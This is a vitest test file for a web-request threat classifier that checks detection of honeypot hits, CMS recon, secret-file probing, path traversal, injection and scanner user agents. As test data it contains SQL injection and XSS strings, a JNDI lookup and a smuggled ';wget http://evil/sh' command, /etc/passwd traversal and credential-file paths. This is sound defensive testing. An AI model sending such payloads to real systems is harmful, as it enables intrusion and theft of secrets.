import { describe, it, expect } from 'vitest'
import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import {
  classify,
  crearClasificador,
  severityRank,
  HONEYPOT_PATHS,
  REGLAS,
  type RequestFacts,
  type ThreatCategory,
} from '../src/lib/security/classify'

const req = (over: Partial<RequestFacts> = {}): RequestFacts => ({
  method: 'GET',
  path: '/',
  query: '',
  userAgent: 'Mozilla/5.0',
  ...over,
})

describe('classify · tráfico legítimo NO matchea', () => {
  const legit = [
    '/',
    '/projects',
    '/projects/slidehub',
    '/notes/mi-articulo',
    '/status',
    '/api/health',
    '/admin',
    '/admin/monitors',
    '/api/admin/clients',
    '/contact',
    '/tools',
  ]
  for (const path of legit) {
    it(`no clasifica ${path}`, () => {
      expect(classify(req({ path }))).toBeNull()
    })
  }

  it('una query normal de navegación no matchea', () => {
    expect(classify(req({ path: '/projects', query: 'sort=recent&page=2' }))).toBeNull()
  })
})

describe('classify · honeypots (crítico)', () => {
  for (const path of HONEYPOT_PATHS) {
    it(`marca honeypot ${path}`, () => {
      const c = classify(req({ path }))
      expect(c?.category).toBe('honeypot')
      expect(c?.severity).toBe('critical')
    })
  }
})

describe('classify · recon de CMS', () => {
  const cases: string[] = ['/wp-content/plugins/x', '/wordpress/', '/administrator', '/phpmyadmin/index.php', '/adminer.php']
  for (const path of cases) {
    it(`marca recon_cms ${path}`, () => {
      expect(classify(req({ path }))?.category).toBe('recon_cms')
    })
  }
})

describe('classify · búsqueda de secretos', () => {
  const cases: [string, ThreatCategory][] = [
    ['/.env', 'secrets_probing'],
    ['/.env.local', 'secrets_probing'],
    ['/.git/config', 'secrets_probing'],
    ['/.aws/credentials', 'secrets_probing'],
    ['/id_rsa', 'secrets_probing'],
    ['/backup.sql', 'secrets_probing'],
    ['/db.bak', 'secrets_probing'],
  ]
  for (const [path, cat] of cases) {
    it(`marca ${cat} ${path}`, () => {
      const c = classify(req({ path }))
      expect(c?.category).toBe(cat)
      expect(c?.severity).toBe('high')
    })
  }
})

describe('classify · backups: rutas propias vs sondeo', () => {
  // El panel de backups, su API y el cron no son ataques (falso positivo que
  // marcaba el backup nocturno como búsqueda de secretos de severidad alta).
  for (const path of ['/admin/backup', '/api/admin/backup', '/api/cron/backup', '/api/cron/backup/']) {
    it(`no marca la ruta propia ${path}`, () => {
      expect(classify(req({ path }))).toBeNull()
    })
  }
  // Cualquier otra forma de buscar backups sigue siendo sondeo.
  for (const path of ['/backup', '/backup/', '/files/backup/db', '/admin/backup.zip', '/api/cron/backup.sql', '/old/backup/site.tar.gz']) {
    it(`sigue marcando ${path}`, () => {
      const c = classify(req({ path }))
      expect(c?.category).toBe('secrets_probing')
      expect(c?.severity).toBe('high')
    })
  }
})

describe('classify · path traversal (incluye codificado)', () => {
  const cases = [
    '/files/../../etc/passwd',
    '/download?file=/etc/passwd',
    '/x/%2e%2e/%2e%2e/etc/passwd', // codificado una vez
    '/a/%252e%252e/config', // doble codificado
  ]
  for (const path of cases) {
    it(`marca path_traversal ${path}`, () => {
      const [p, q] = path.split('?')
      expect(classify(req({ path: p!, query: q ?? '' }))?.category).toBe('path_traversal')
    })
  }
})

describe('classify · inyección (path y query)', () => {
  const cases = [
    { path: '/search', query: "q=' or 1=1--" },
    { path: '/items', query: 'id=1 union select password from users' },
    { path: '/x', query: 'name=<script>alert(1)</script>' },
    { path: '/api/${jndi:ldap://evil}', query: '' },
    { path: '/run', query: ';wget http://evil/sh' },
  ]
  for (const c of cases) {
    it(`marca injection ${c.path}?${c.query}`, () => {
      expect(classify(req(c))?.category).toBe('injection')
    })
  }
})

describe('classify · bots ofensivos por User-Agent', () => {
  for (const ua of ['sqlmap/1.7', 'Mozilla/5.0 nikto', 'nuclei - open-source', 'masscan/1.3']) {
    it(`marca bad_bot con UA ${ua}`, () => {
      expect(classify(req({ path: '/', userAgent: ua }))?.category).toBe('bad_bot')
    })
  }
  it('un UA de navegador normal no matchea', () => {
    expect(classify(req({ path: '/', userAgent: 'Mozilla/5.0 (Windows NT 10.0) Chrome/120' }))).toBeNull()
  })
})

describe('classify · anomalía de protocolo', () => {
  for (const method of ['TRACE', 'CONNECT', 'TRACK']) {
    it(`marca protocol_anomaly método ${method}`, () => {
      expect(classify(req({ method, path: '/' }))?.category).toBe('protocol_anomaly')
    })
  }
  it('GET/POST/PUT normales no matchean por método', () => {
    for (const method of ['GET', 'POST', 'PUT', 'DELETE'])
      expect(classify(req({ method, path: '/projects' }))).toBeNull()
  })
})

describe('classify · robustez', () => {
  it('no lanza con entradas raras', () => {
    expect(() => classify(req({ path: '%', query: '%%%' }))).not.toThrow()
    expect(() => classify({ method: '', path: '', query: undefined, userAgent: null })).not.toThrow()
  })
})

describe('severityRank', () => {
  it('ordena de menor a mayor', () => {
    expect(severityRank('low')).toBeLessThan(severityRank('medium'))
    expect(severityRank('medium')).toBeLessThan(severityRank('high'))
    expect(severityRank('high')).toBeLessThan(severityRank('critical'))
  })
})

// Los mismos casos que prueban los sensores de otros lenguajes. Un caso nuevo se
// añade al JSON, no aquí: así un puerto no puede quedarse atrás en silencio.
type Caso = {
  ruta: string
  metodo?: string
  consulta?: string
  ua?: string
  cabeceras?: string[]
  regla: string | null
  bloquea?: boolean
  porque?: string
}
const { casos } = JSON.parse(
  readFileSync(join(__dirname, 'fixtures/micro-siem-casos.json'), 'utf8')
) as { casos: Caso[] }

describe('classify · casos compartidos entre lenguajes', () => {
  for (const c of casos) {
    const nombre = [c.metodo, c.ruta, c.consulta && `?${c.consulta}`, c.ua && `UA ${c.ua}`, c.cabeceras?.join()].filter(Boolean).join(' ')
    it(`${c.regla ?? `legítimo (${c.porque})`} · ${nombre}`, () => {
      const r = classify(
        req({ method: c.metodo ?? 'GET', path: c.ruta, query: c.consulta ?? '', userAgent: c.ua ?? 'Mozilla/5.0', cabeceras: c.cabeceras })
      )
      expect(r?.ruleId ?? null).toBe(c.regla)
      if (r) expect(r.bloquea).toBe(c.bloquea)
    })
  }

  it('cada regla del catálogo tiene al menos un caso', () => {
    const probadas = new Set(casos.map((c) => c.regla))
    expect(REGLAS.map((r) => r.id).filter((id) => !probadas.has(id))).toEqual([])
  })
})

describe('classify · reglas que solo observan', () => {
  it('van con severidad baja: no cuentan para la ráfaga del cron ni como ruta previa', () => {
    for (const r of REGLAS) expect(r.bloquea ? r.severity !== 'low' : r.severity === 'low', r.id).toBe(true)
  })
  it('un ataque dentro de una ruta que solo se observa sigue bloqueando', () => {
    expect(classify(req({ path: '/index.php', query: 'id=1 or 1=1' }))).toMatchObject({ category: 'injection', bloquea: true })
  })
})

describe('crearClasificador · ajustes por proyecto', () => {
  it('una ruta propia sale de las reglas de nombre, no de las de inyección', () => {
    const c = crearClasificador({ rutasPropias: ['/actuator/health'] })
    expect(c(req({ path: '/actuator/health' }))).toBeNull()
    expect(c(req({ path: '/actuator/env' }))?.bloquea).toBe(true)
    expect(c(req({ path: '/actuator/health', query: 'x=<script>' }))?.category).toBe('injection')
  })
  it('se puede apagar una regla y cambiar los señuelos', () => {
    const c = crearClasificador({ sinReglas: ['recon_cms.wordpress', 'recon_cms.otra_tecnologia'], honeypots: new Set(['/panel-viejo']) })
    expect(c(req({ path: '/wp-login.php' }))).toBeNull()
    expect(c(req({ path: '/panel-viejo' }))?.category).toBe('honeypot')
  })
  it('una regla propia que bloquea gana a las del catálogo', () => {
    const c = crearClasificador({
      reglasExtra: [{ id: 'propia.php', category: 'recon_cms', severity: 'high', bloquea: true, campo: 'ruta', patrones: [/\.php$/] }],
    })
    expect(c(req({ path: '/lo-que-sea.php' }))?.ruleId).toBe('propia.php')
  })
})

describe('classify · una entrada enorme no lo frena', () => {
  // El clasificador corre en todos los requests: una expresión que se dispare con
  // la entrada adecuada sería una forma de tumbar el sitio desde la propia defensa.
  for (const trozo of ['%', '<a ', "'", "' ", '/*', '/**/', '../', 'or a', '${', 'union select ', 'javascript:', '%41', '"/ ', '/backup-', '1']) {
    it(`14 KB de ${JSON.stringify(trozo)}`, () => {
      const carga = trozo.repeat(Math.ceil(14_000 / trozo.length))
      const t = performance.now()
      classify(req({ path: `/${carga}`, query: carga, userAgent: carga }))
      expect(performance.now() - t).toBeLessThan(250)
    })
  }
})
